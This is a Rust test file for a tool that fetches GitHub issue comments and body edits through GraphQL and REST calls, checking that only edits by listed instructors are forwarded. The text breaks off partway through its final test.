const RENAMED_BY_OUTSIDER: &str = r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":2,"nodes":[{"__typename":"LabeledEvent","createdAt":"2026-10-04T10:00:00Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:ready"}},{"__typename":"RenamedTitleEvent","createdAt":"2026-10-04T10:30:00Z","actor":{"__typename":"User","login":"outsider"}}]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"outsider"}}]}}}}}"#;

#[test]
fn text_check_sends_one_graphql_call_per_check_and_uses_the_instructors_it_is_given() {
    let fake = FakeTracker::answering([
        Answer::ok(RENAMED_BY_OUTSIDER),
        Answer::ok(RENAMED_BY_OUTSIDER),
        Answer::ok(RENAMED_BY_OUTSIDER),
    ]);
    assert_eq!(
        fake.text_check(
            REPO,
            10.into(),
            "2026-10-04T10:00:00Z",
            &names(&["rawphp"]),
            &[]
        )
        .unwrap(),
        TextCheck::Changed
    );
    assert_eq!(
        fake.text_check(
            REPO,
            10.into(),
            "2026-10-04T10:30:01Z",
            &names(&["rawphp"]),
            &[]
        )
        .unwrap(),
        TextCheck::Unchanged
    );
    assert_eq!(
        fake.text_check(
            REPO,
            10.into(),
            "2026-10-04T10:00:00Z",
            &names(&["outsider"]),
            &[]
        )
        .unwrap(),
        TextCheck::Unchanged
    );
    let calls = fake.calls();
    assert_eq!(calls.len(), 3);
    for call in calls {
        assert_eq!(call.len(), 10);
        assert_eq!(call[..3], args(&["api", "graphql", "-f"])[..]);
        assert!(call[3].starts_with("query=query($owner: String!, $name: String!"));
        assert!(call[3].contains("RENAMED_TITLE_EVENT"));
        assert_eq!(
            call[4..],
            args(&[
                "-f",
                "owner=rawphp",
                "-f",
                "name=softfac",
                "-F",
                "number=10"
            ])[..]
        );
    }
}

const MARKER: &str = "<!-- softfac -->";
const STATUS_MARKER: &str = "<!-- softfac:status -->";

fn drop_of(id: &str, reason: DropReason) -> Dropped {
    Dropped {
        id: id.into(),
        reason,
    }
}

const ACT_SINCE: &str = "2026-10-04T10:00:00Z";
const WRITTEN: &str = "2026-10-04T10:01:00Z";
const EDIT_AT: &str = "2026-10-04T10:20:00Z";

fn comments_call() -> Vec<String> {
    args(&[
        "api",
        &format!("repos/rawphp/softfac/issues/6/comments?since={ACT_SINCE}&per_page=100"),
        "--paginate",
    ])
}

fn body_edit_call() -> Vec<String> {
    args(&[
        "api",
        "graphql",
        "-f",
        &format!("query={ACTIVITY_QUERY}"),
        "-f",
        "owner=rawphp",
        "-f",
        "name=softfac",
        "-F",
        "number=6",
    ])
}

fn editor_call(node_ids: &[String]) -> Vec<String> {
    let mut call = args(&[
        "api",
        "graphql",
        "-f",
        &format!("query={COMMENT_EDITOR_QUERY}"),
    ]);
    for id in node_ids {
        call.push("-f".into());
        call.push(format!("ids[]={id}"));
    }
    call
}

fn ids(list: &[&str]) -> Vec<String> {
    list.iter().map(|id| id.to_string()).collect()
}

fn rest_node(id: u64, author: Option<&str>, at: &str, body: &str) -> Value {
    json!({
        "id": id,
        "user": author.map(|login| json!({"login": login, "type": "User"})),
        "node_id": format!("IC_{id}"),
        "created_at": at,
        "updated_at": at,
        "body": body,
    })
}

fn edited_rest_node(id: u64, author: &str, created: &str, updated: &str, body: &str) -> Value {
    let mut node = rest_node(id, Some(author), created, body);
    node["updated_at"] = json!(updated);
    node
}

fn rest_reply(nodes: &[Value]) -> String {
    serde_json::to_string(nodes).unwrap()
}

fn body_reply_raw(body: &str, last: Option<Edit>, nodes: &[Edit], total: usize) -> String {
    json!({"data": {"repository": {"issue": {
        "body": body,
        "lastEditedAt": last.map(|(at, _)| at),
        "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
        "userContentEdits": edits_json(nodes, total),
    }}}})
    .to_string()
}

fn activity_body_reply(body: &str, edited: Option<Edit>) -> String {
    let mut history = vec![e(CREATED, "tom")];
    history.extend(edited);
    body_reply_raw(body, edited, &newest_first(&history), history.len())
}

fn editor_reply_raw(last: Option<Edit>, nodes: &[Edit], total: usize, id: &str) -> String {
    json!({"data": {"nodes": [{
        "id": id,
        "lastEditedAt": last.map(|(at, _)| at),
        "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
        "userContentEdits": edits_json(nodes, total),
    }]}})
    .to_string()
}

fn editors_reply(answers: &[String]) -> String {
    let nodes: Vec<Value> = answers
        .iter()
        .flat_map(|answer| {
            let json: Value = serde_json::from_str(answer).unwrap();
            json["data"]["nodes"].as_array().unwrap().clone()
        })
        .collect();
    json!({"data": {"nodes": nodes}}).to_string()
}

fn editor_reply_for(last: Option<Edit>, id: &str) -> String {
    let mut history = vec![e(CREATED, "tom")];
    history.extend(last);
    editor_reply_raw(last, &newest_first(&history), history.len(), id)
}

fn editor_reply(last: Option<Edit>) -> String {
    editor_reply_for(last, "IC_7")
}

fn editor_reply_history(last: Option<Edit>, oldest_first: &[Edit]) -> String {
    editor_reply_raw(
        last,
        &newest_first(oldest_first),
        oldest_first.len(),
        "IC_7",
    )
}

fn activity_of(fake: &FakeTracker, who: &[&str]) -> Activity {
    fake.activity_since(REPO, 6.into(), ACT_SINCE, &names(who))
        .unwrap()
}

fn activity_error(fake: &FakeTracker, who: &[&str]) -> TrackerError {
    fake.activity_since(REPO, 6.into(), ACT_SINCE, &names(who))
        .unwrap_err()
}

fn ids_of(activity: &Activity) -> Vec<&str> {
    activity.comments.iter().map(|c| c.id.as_str()).collect()
}

fn answering(answers: &[String]) -> FakeTracker {
    FakeTracker::answering(answers.iter().map(|answer| Answer::ok(answer.as_str())))
}

fn kept_after(answer: &str) -> bool {
    let fake = answering(&[
        rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
        answer.to_string(),
        activity_body_reply("b", None),
    ]);
    !activity_of(&fake, &["tom", "amy"]).comments.is_empty()
}

fn dropped_after(answer: &str) -> Vec<Dropped> {
    let fake = answering(&[
        rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
        answer.to_string(),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom", "amy"]);
    assert_eq!(
        activity.comments,
        vec![],
        "a dropped comment is not forwardable"
    );
    activity.dropped
}

#[test]
fn activity_reads_the_real_shapes_and_makes_both_calls() {
    let real_rest = r#"[{"id":5978910929,"user":{"login":"rawphp","id":1,"type":"User"},"created_at":"2026-10-04T10:13:16Z","updated_at":"2026-10-04T10:13:16Z","body":"please use serde"}]"#;
    let real_graphql = r#"{"data":{"repository":{"issue":{"body":"Outcome text","lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"rawphp"}}]}}}}}"#;
    let fake = answering(&[real_rest.into(), real_graphql.into()]);
    assert_eq!(
        activity_of(&fake, &["rawphp"]),
        Activity {
            comments: vec![Comment {
                id: "5978910929".into(),
                author: "rawphp".into(),
                created_at: "2026-10-04T10:13:16Z".into(),
                body: "please use serde".into(),
            }],
            body_edit: None,
            dropped: vec![],
        }
    );
    assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);
}

#[test]
fn activity_returns_the_comment_and_the_body_edit_of_an_instructor_with_the_exact_calls() {
    let fake = answering(&[
            r#"[{"id":5,"node_id":"IC_5","user":{"login":"rawphp","type":"User"},"created_at":"2026-10-04T10:13:17Z","updated_at":"2026-10-04T10:13:17Z","body":"hi"}]"#.into(),
            r#"{"data":{"repository":{"issue":{"body":"b","lastEditedAt":"2026-10-04T10:13:18Z","editor":{"__typename":"User","login":"rawphp"},"userContentEdits":{"totalCount":2,"nodes":[{"editedAt":"2026-10-04T10:13:18Z","editor":{"__typename":"User","login":"rawphp"}},{"editedAt":"2026-10-04T10:00:00Z","editor":{"__typename":"User","login":"rawphp"}}]}}}}}"#.into(),
        ]);
    let activity = fake
        .activity_since(REPO, 6.into(), "2026-10-04T10:13:16Z", &names(&["rawphp"]))
        .unwrap();
    assert_eq!(
        activity,
        Activity {
            comments: vec![Comment {
                id: "5".into(),
                author: "rawphp".into(),
                created_at: "2026-10-04T10:13:17Z".into(),
                body: "hi".into(),
            }],
            body_edit: Some(BodyEdit {
                edited_at: "2026-10-04T10:13:18Z".into(),
                editor: "rawphp".into(),
                body: "b".into(),
            }),
            dropped: vec![],
        }
    );
    let calls = fake.calls();
    assert_eq!(calls.len(), 2);
    assert_eq!(
        calls[0],
        args(&[
            "api",
            "repos/rawphp/softfac/issues/6/comments?since=2026-10-04T10:13:16Z&per_page=100",
            "--paginate"
        ])
    );
    assert_eq!(calls[1][..2], args(&["api", "graphql"])[..]);
}

#[test]
fn the_activity_query_asks_only_for_the_body_edit() {
    for field in [
        "body",
        "lastEditedAt",
        "body lastEditedAt editor { __typename login }",
        "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
        "$owner",
        "$name",
        "$number",
    ] {
        assert!(ACTIVITY_QUERY.contains(field), "missing {field}");
    }
    assert!(!ACTIVITY_QUERY.contains("comments"));
}

#[test]
fn the_comment_editor_query_asks_who_last_edited_a_comment_by_node_id() {
    for part in [
        "$ids: [ID!]!",
        "nodes(ids: $ids)",
        "... on Comment { id lastEditedAt",
        "editor { __typename login }",
        "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
    ] {
        assert!(COMMENT_EDITOR_QUERY.contains(part), "missing {part}");
    }
}

#[test]
fn the_activity_queries_are_softfacs_byte_for_byte() {
    assert_eq!(
        ACTIVITY_QUERY,
        "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { issue(number: $number) { body lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
    );
    assert_eq!(
        COMMENT_EDITOR_QUERY,
        "query($ids: [ID!]!) { nodes(ids: $ids) { ... on Comment { id lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
    );
}

#[test]
fn activity_returns_a_comment_that_is_only_on_a_later_page() {
    let page1 = rest_reply(&[rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first")]);
    let page2 = rest_reply(&[rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second")]);
    let paged = answering(&[format!("{page1}{page2}"), activity_body_reply("b", None)]);
    assert_eq!(ids_of(&activity_of(&paged, &["tom"])), vec!["1", "2"]);
    let merged = answering(&[
        rest_reply(&[
            rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first"),
            rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second"),
        ]),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&merged, &["tom"])), vec!["1", "2"]);
}

#[test]
fn activity_time_boundary_is_exclusive() {
    let fake = answering(&[
        rest_reply(&[
            rest_node(1, Some("tom"), "2026-10-04T09:59:59Z", "before"),
            rest_node(2, Some("tom"), ACT_SINCE, "equal"),
            rest_node(3, Some("tom"), "2026-10-04T10:00:01Z", "after"),
        ]),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["3"]);
}

#[test]
fn activity_ignores_a_comment_that_was_only_edited_after_since() {
    let old = edited_rest_node(
        1,
        "tom",
        "2026-10-04T09:00:00Z",
        "2026-10-04T10:30:00Z",
        "later",
    );
    let fake = answering(&[rest_reply(&[old]), activity_body_reply("b", None)]);
    assert_eq!(activity_of(&fake, &["tom"]).comments, vec![]);
    assert_eq!(fake.calls().len(), 2);
}

#[test]
fn activity_keeps_only_instructors_case_insensitively() {
    let fake = answering(&[
        rest_reply(&[
            rest_node(1, Some("TomKaczocha"), "2026-10-04T10:01:00Z", "mixed case"),
            rest_node(
                2,
                Some("stranger"),
                "2026-10-04T10:02:00Z",
                "not one of ours",
            ),
            rest_node(
                3,
                Some("tomkaczocha-bot"),
                "2026-10-04T10:03:00Z",
                "prefix only",
            ),
        ]),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tomkaczocha"]);
    let kept: Vec<(&str, &str)> = activity
        .comments
        .iter()
        .map(|c| (c.id.as_str(), c.author.as_str()))
        .collect();
    assert_eq!(kept, vec![("1", "TomKaczocha")]);
}

#[test]
fn activity_with_no_instructors_returns_nothing() {
    let fake = answering(&[
        rest_reply(&[rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "hi")]),
        activity_body_reply("b", Some(e("2026-10-04T10:05:00Z", "tom"))),
    ]);
    let activity = activity_of(&fake, &[]);
    assert_eq!(activity.comments, vec![]);
    assert_eq!(activity.body_edit, None);
}

#[test]
fn activity_leaves_out_the_factorys_own_comments_whoever_wrote_them() {
    let fake = answering(&[
        rest_reply(&[
            rest_node(
                1,
                Some("tom"),
                "2026-10-04T10:01:00Z",
                &format!("a question\n\n{MARKER}"),
            ),
            rest_node(
                2,
                Some("tom"),
                "2026-10-04T10:02:00Z",
                &format!("state\n\n{STATUS_MARKER}"),
            ),
            rest_node(3, Some("tom"), "2026-10-04T10:03:00Z", "a real instruction"),
        ]),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["3"]);
}

#[test]
fn a_claim_comment_by_an_instructor_is_never_read_as_feedback() {
    for body in [
        "Claimed by machine trilogy-mac.\n\n<!-- softfac:claim trilogy-mac -->",
        "Claimed by machine mac-1.\n\n<!-- foundry:claim owner__repo__6__1 mac-1 -->",
    ] {
        let fake = answering(&[
            rest_reply(&[rest_node(7, Some("tom"), LATER, body)]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(activity_of(&fake, &["tom"]).comments, vec![], "{body}");
    }
}

mod a_ruling_comment {
    use super::*;
    use crate::factory::arbiter::{Ruling, Verdict, comment};

    fn posted() -> String {
        let run = foundry_proto::factory::RunId::new("owner/repo", 6, 1).unwrap();
        comment(
            &run,
            1,
            &"a".repeat(40),
            &[Ruling {
                id: "F1".into(),
                verdict: Verdict::Wrong,
                reason: "the case is covered".into(),
            }],
        )
    }

    #[test]
    fn by_an_instructor_s_login_is_never_read_as_the_issue_s_feedback() {
        let fake = answering(&[
            rest_reply(&[
                rest_node(7, Some("tom"), "2026-10-04T10:01:00Z", &posted()),
                rest_node(
                    8,
                    Some("tom"),
                    "2026-10-04T10:02:00Z",
                    "settle F1: the foundry-arbiter ruling is right",
                ),
            ]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["8"]);
    }

    #[test]
    fn by_an_instructor_s_login_is_never_read_as_the_pull_request_s_feedback() {
        let body = posted();
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                &body,
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(21, &body, "2026-10-04T11:00:00Z", "rawphp")],
        ));
        assert_eq!(got, vec![]);
    }
}

#[test]
fn activity_ignores_deleted_authors_and_lists_the_comments_oldest_first() {
    let fake = answering(&[
        rest_reply(&[
            rest_node(3, Some("tom"), "2026-10-04T10:03:00Z", "third"),
            rest_node(4, None, "2026-10-04T10:04:00Z", "ghost"),
            rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first"),
            rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second"),
        ]),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["1", "2", "3"]);
}

#[test]
fn an_unedited_comment_costs_no_extra_call() {
    let fake = answering(&[
        rest_reply(&[rest_node(1, Some("tom"), WRITTEN, "hi")]),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["1"]);
    assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);
}

#[test]
fn a_comment_edited_by_an_instructor_is_kept_after_one_extra_call() {
    let fake = answering(&[
        rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "fixed")]),
        editor_reply(Some(e(EDIT_AT, "Tom"))),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(ids_of(&activity), vec!["7"]);
    assert_eq!(activity.comments[0].body, "fixed");
    assert_eq!(
        fake.calls(),
        vec![
            comments_call(),
            editor_call(&ids(&["IC_7"])),
            body_edit_call()
        ]
    );
}

#[test]
fn the_real_comment_edit_history_shape_is_read() {
    let real = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":"2026-10-04T10:20:00Z","editor":{"__typename":"User","login":"rawphp"},"userContentEdits":{"totalCount":2,"nodes":[{"editedAt":"2026-10-04T10:20:00Z","editor":{"__typename":"User","login":"rawphp"}},{"editedAt":"2026-10-04T10:01:00Z","editor":{"__typename":"User","login":"rawphp"}}]}}]}}"#;
    let fake = answering(&[
        rest_reply(&[edited_rest_node(7, "rawphp", WRITTEN, EDIT_AT, "x")]),
        real.into(),
        activity_body_reply("b", None),
    ]);
    assert_eq!(ids_of(&activity_of(&fake, &["rawphp"])), vec!["7"]);
}

#[test]
fn a_comment_edited_by_a_non_instructor_or_a_deleted_account_is_dropped_as_edited_by_someone_else()
{
    let fake = answering(&[
        rest_reply(&[
            edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "rewritten"),
            rest_node(8, Some("tom"), "2026-10-04T10:02:00Z", "plain"),
        ]),
        editor_reply(Some(e(EDIT_AT, "stranger"))),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(ids_of(&activity), vec!["8"]);
    assert_eq!(
        activity.dropped,
        vec![drop_of("7", DropReason::EditedByOther)]
    );
    assert_eq!(
        dropped_after(&editor_reply(Some(e(EDIT_AT, NOBODY)))),
        vec![drop_of("7", DropReason::EditedByOther)]
    );
}

#[test]
fn a_comment_any_non_instructor_edited_is_dropped_though_an_instructor_edited_it_last() {
    let other = vec![drop_of("7", DropReason::EditedByOther)];
    assert_eq!(
        dropped_after(&editor_reply_history(
            Some(e(EDIT_AT, "tom")),
            &[e("2026-10-04T09:00:00Z", "stranger"), e(EDIT_AT, "tom")]
        )),
        other
    );
    assert_eq!(
        dropped_after(&editor_reply_history(
            Some(e(EDIT_AT, "tom")),
            &[
                e("2026-10-04T10:05:00Z", "tom"),
                e("2026-10-04T10:10:00Z", "stranger"),
                e(EDIT_AT, "tom")
            ]
        )),
        other
    );
    assert_eq!(
        dropped_after(&editor_reply_history(
            Some(e(EDIT_AT, "tom")),
            &[e("2026-10-04T10:05:00Z", NOBODY), e(EDIT_AT, "tom")]
        )),
        other
    );
    assert_eq!(
        dropped_after(&editor_reply_raw(
            Some(e(EDIT_AT, "tom")),
            &[e(EDIT_AT, "tom"), e("2026-10-04T10:10:00Z", "stranger")],
            150,
            "IC_7"
        )),
        other
    );
}

#[test]
fn a_comment_only_instructors_edited_or_never_edited_is_kept() {
    assert!(kept_after(&editor_reply_history(
        Some(e(EDIT_AT, "Tom")),
        &[e("2026-10-04T10:05:00Z", "tom"), e(EDIT_AT, "Tom")]
    )));
    assert!(kept_after(&editor_reply_history(None, &[])));
    assert!(kept_after(&editor_reply_history(
        None,
        &[e(CREATED, "tom")]
    )));
    assert!(kept_after(&editor_reply(None)));
}

#[test]
fn a_history_too_long_to_check_drops_the_comment_as_unverifiable() {
    let times: Vec<String> = (0..100)
        .map(|i| format!("2026-10-04T10:{}:{}Z", pad(2 + i / 60), pad(i % 60)))
        .collect();
    let edits = |n: usize| -> Vec<Edit> { times[..n].iter().map(|t| e(t, "tom")).collect() };
    assert!(kept_after(&editor_reply_history(
        Some(e(&times[98], "tom")),
        &edits(99)
    )));
    assert_eq!(
        dropped_after(&editor_reply_history(
            Some(e(&times[99], "tom")),
            &edits(100)
        )),
        vec![drop_of("7", DropReason::Unverifiable)]
    );
    let nodes = [e(EDIT_AT, "tom"), e(CREATED, "tom")];
    assert!(kept_after(&editor_reply_raw(
        Some(e(EDIT_AT, "tom")),
        &nodes,
        2,
        "IC_7"
    )));
    assert_eq!(
        dropped_after(&editor_reply_raw(
            Some(e(EDIT_AT, "tom")),
            &nodes,
            5,
            "IC_7"
        )),
        vec![drop_of("7", DropReason::Unverifiable)]
    );
}

#[test]
fn a_history_whose_newest_entry_is_not_the_latest_edit_is_unverifiable() {
    let last = e(EDIT_AT, "tom");
    let create = e(CREATED, "tom");
    let cases: [&[Edit]; 4] = [
        &[e("2026-10-04T10:19:00Z", "tom"), create],
        &[e(EDIT_AT, "amy"), create],
        &[create],
        &[],
    ];
    for nodes in cases {
        assert_eq!(
            dropped_after(&editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")),
            vec![drop_of("7", DropReason::Unverifiable)]
        );
    }
    assert!(kept_after(&editor_reply_raw(
        Some(last),
        &[e(EDIT_AT, "tom"), create],
        2,
        "IC_7"
    )));
}

#[test]
fn a_comment_whose_last_editor_is_not_an_instructor_is_dropped_however_the_history_reads() {
    let create = e(CREATED, "tom");
    for who in [Who::User("stranger"), NOBODY] {
        let last = e(EDIT_AT, who);
        let cases: [&[Edit]; 4] = [
            &[],
            &[e(EDIT_AT, "tom"), create],
            &[e(EDIT_AT, "amy"), create],
            &[e(EDIT_AT, who), create],
        ];
        for nodes in cases {
            assert!(
                !kept_after(&editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")),
                "{}",
                editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")
            );
        }
    }
}

#[test]
fn a_comment_that_cannot_be_looked_up_or_is_gone_is_dropped_and_not_reported() {
    let mut no_id = edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x");
    no_id["node_id"] = Value::Null;
    let mut no_update = rest_node(8, Some("tom"), WRITTEN, "y");
    no_update["updated_at"] = Value::Null;
    no_update["node_id"] = Value::Null;
    let fake = answering(&[
        rest_reply(&[no_id, no_update]),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(activity.comments, vec![]);
    assert_eq!(activity.dropped, vec![]);
    assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);

    let gone = answering(&[
        rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
        r#"{"data":{"nodes":[null]}}"#.into(),
        activity_body_reply("b", None),
    ]);
    let gone_activity = activity_of(&gone, &["tom"]);
    assert_eq!(gone_activity.comments, vec![]);
    assert_eq!(gone_activity.dropped, vec![]);
}

#[test]
fn only_edited_comments_by_instructors_are_looked_up_in_one_call_oldest_first() {
    let fake = answering(&[
        rest_reply(&[
            edited_rest_node(9, "tom", "2026-10-04T10:03:00Z", EDIT_AT, "c"),
            edited_rest_node(8, "stranger", "2026-10-04T10:02:00Z", EDIT_AT, "not ours"),
            edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "a"),
            rest_node(5, Some("stranger"), "2026-10-04T10:04:00Z", "plain"),
        ]),
        editors_reply(&[
            editor_reply_for(Some(e(EDIT_AT, "stranger")), "IC_9"),
            editor_reply(Some(e(EDIT_AT, "tom"))),
        ]),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(ids_of(&activity), vec!["7"]);
    assert_eq!(
        activity.dropped,
        vec![drop_of("9", DropReason::EditedByOther)]
    );
    assert_eq!(
        fake.calls(),
        vec![
            comments_call(),
            editor_call(&ids(&["IC_7", "IC_9"])),
            body_edit_call()
        ]
    );
}

#[test]
fn edited_comments_are_looked_up_100_to_a_call() {
    let numbers: Vec<u64> = (0..101).map(|i| 1000 + i).collect();
    let at = |i: usize| format!("2026-10-04T10:{}:{}Z", pad(i / 60), pad(i % 60));
    let answer = |some: &[u64]| {
        editors_reply(
            &some
                .iter()
                .map(|id| editor_reply_for(Some(e(EDIT_AT, "tom")), &format!("IC_{id}")))
                .collect::<Vec<_>>(),
        )
    };
    let nodes: Vec<Value> = numbers
        .iter()
        .enumerate()
        .map(|(i, id)| edited_rest_node(*id, "tom", &at(i + 1), EDIT_AT, "x"))
        .collect();
    let fake = answering(&[
        rest_reply(&nodes),
        answer(&numbers[..100]),
        answer(&numbers[100..]),
        activity_body_reply("b", None),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(activity.comments.len(), 101);
    let node_ids: Vec<String> = numbers.iter().map(|id| format!("IC_{id}")).collect();
    assert_eq!(
        fake.calls(),
        vec![
            comments_call(),
            editor_call(&node_ids[..100]),
            editor_call(&node_ids[100..]),
            body_edit_call()
        ]
    );
}

#[test]
fn dropped_comments_are_listed_oldest_first_beside_the_forwardable_ones_and_the_body_edit_is_left_alone()
 {
    let fake = answering(&[
        rest_reply(&[
            edited_rest_node(9, "tom", "2026-10-04T10:03:00Z", EDIT_AT, "c"),
            rest_node(8, Some("tom"), "2026-10-04T10:02:00Z", "kept"),
            edited_rest_node(7, "tom", "2026-10-04T10:01:00Z", EDIT_AT, "a"),
        ]),
        editors_reply(&[
            editor_reply(Some(e(EDIT_AT, "stranger"))),
            editor_reply_raw(Some(e(EDIT_AT, "tom")), &[], 0, "IC_9"),
        ]),
        activity_body_reply("new body", Some(e(EDIT_AT, "tom"))),
    ]);
    let activity = activity_of(&fake, &["tom"]);
    assert_eq!(ids_of(&activity), vec!["8"]);
    assert_eq!(
        activity.dropped,
        vec![
            drop_of("7", DropReason::EditedByOther),
            drop_of("9", DropReason::Unverifiable)
        ]
    );
    assert_eq!(
        activity.body_edit.map(|edit| edit.body).as_deref(),
        Some("new body")
    );
}

#[test]
fn a_failing_or_unreadable_editor_lookup_is_an_error() {
    let list = rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]);
    let failing = FakeTracker::answering([Answer::ok(list.as_str()), Answer::fail(1, "boom")]);
    let error = activity_error(&failing, &["tom"]);
    assert_eq!(
        error,
        TrackerError::Other {
            kind: OtherKind::Failed,
            message: format!(
                "`{}` exited with status 1: boom",
                command_text(&editor_call(&ids(&["IC_7"])))
            )
        }
    );
    let old_shape = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":"2026-10-04T10:20:00Z","editor":{"login":"tom"}}]}}"#;
    let no_total = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":null,"editor":null,"userContentEdits":{"nodes":[]}}]}}"#;
    for bad in [
        old_shape,
        no_total,
        "nope",
        r#"{"errors":[{"message":"x"}]}"#,
    ] {
        let fake = answering(&[list.clone(), bad.into()]);
        let parse = activity_error(&fake, &["tom"]);
        assert!(
            is_parse_error_of(Some(parse), &editor_call(&ids(&["IC_7"]))),
            "{bad}"
        );
    }
}

#[test]
fn a_body_edit_by_an_instructor_after_since_is_the_activitys_body_edit() {
    let fake = answering(&[
        "[]".into(),
        activity_body_reply("new body", Some(e("2026-10-04T10:30:00Z", "Tom"))),
    ]);
    assert_eq!(
        activity_of(&fake, &["tom"]).body_edit,
        Some(BodyEdit {
            edited_at: "2026-10-04T10:30:00Z".into(),
            editor: "Tom".into(),
            body: "new body".into(),
        })
    );
}

#[test]
fn no_body_edit_when_its_editor_is_not_an_instructor_it_was_never_edited_or_it_is_not_after_since()
{
    let body_edit_of =
        |reply: String| activity_of(&answering(&["[]".into(), reply]), &["tom"]).body_edit;
    assert_eq!(
        body_edit_of(activity_body_reply(
            "b",
            Some(e("2026-10-04T10:30:00Z", "stranger"))
        )),
        None
    );
    assert_eq!(body_edit_of(activity_body_reply("b", None)), None);
    assert_eq!(
        body_edit_of(activity_body_reply(
            "b",
            Some(e("2026-10-04T09:30:00Z", "tom"))
        )),
        None
    );
    assert_eq!(
        body_edit_of(activity_body_reply("b", Some(e(ACT_SINCE, "tom")))),
        None
    );
}

#[test]
fn a_strangers_edit_after_since_keeps_the_body_from_being_forwarded_whoever_edited_last() {
    let last = e("2026-10-04T10:40:00Z", "tom");
    let history = [
        e(CREATED, "tom"),
        e("2026-10-04T10:30:00Z", "stranger"),
        last,
    ];
    let fake = answering(&[
        "[]".into(),
        body_reply_raw("b", Some(last), &newest_first(&history), 3),
    ]);
    assert_eq!(activity_of(&fake, &["tom"]).body_edit, None);
    let early = [e(CREATED, "stranger"), e("2026-10-04T10:30:00Z", "tom")];
    let fine = answering(&[
        "[]".into(),
        body_reply_raw(
            "b",
            Some(e("2026-10-04T10:30:00Z", "tom")),
            &newest_first(&early),
            2,
        ),
    ]);
    assert_eq!(
        activity_of(&fine, &["tom"])
            .body_edit
            .map(|edit| edit.edited_at)
            .as_deref(),
        Some("2026-10-04T10:30:00Z")
    );
}

#[test]
fn a_strangers_edit_in_the_same_second_as_since_keeps_the_body_from_being_forwarded() {
    let body_edit_with_stranger_at = |at: &str| {
        let last = e("2026-10-04T10:05:00Z", "tom");
        let history = [e(CREATED, "tom"), e(at, "stranger"), last];
        let fake = answering(&[
            "[]".into(),
            body_reply_raw("b", Some(last), &newest_first(&history), 3),
        ]);
        activity_of(&fake, &["tom"]).body_edit
    };
    assert_eq!(body_edit_with_stranger_at(ACT_SINCE), None);
    assert_eq!(
        body_edit_with_stranger_at("2026-10-04T09:59:59Z")
            .map(|edit| edit.edited_at)
            .as_deref(),
        Some("2026-10-04T10:05:00Z")
    );
}

#[test]
fn a_body_edit_by_an_app_with_an_instructors_login_is_not_forwarded() {
    let app = bot("tom");
    let at = "2026-10-04T10:30:00Z";
    let last_bot = e(at, app);
    let a = answering(&[
        "[]".into(),
        body_reply_raw(
            "b",
            Some(last_bot),
            &newest_first(&[e(CREATED, "tom"), last_bot]),
            2,
        ),
    ]);
    assert_eq!(activity_of(&a, &["tom"]).body_edit, None);
    let last = e("2026-10-04T10:40:00Z", "tom");
    let history = [e(CREATED, "tom"), last_bot, last];
    let b = answering(&[
        "[]".into(),
        body_reply_raw("b", Some(last), &newest_first(&history), 3),
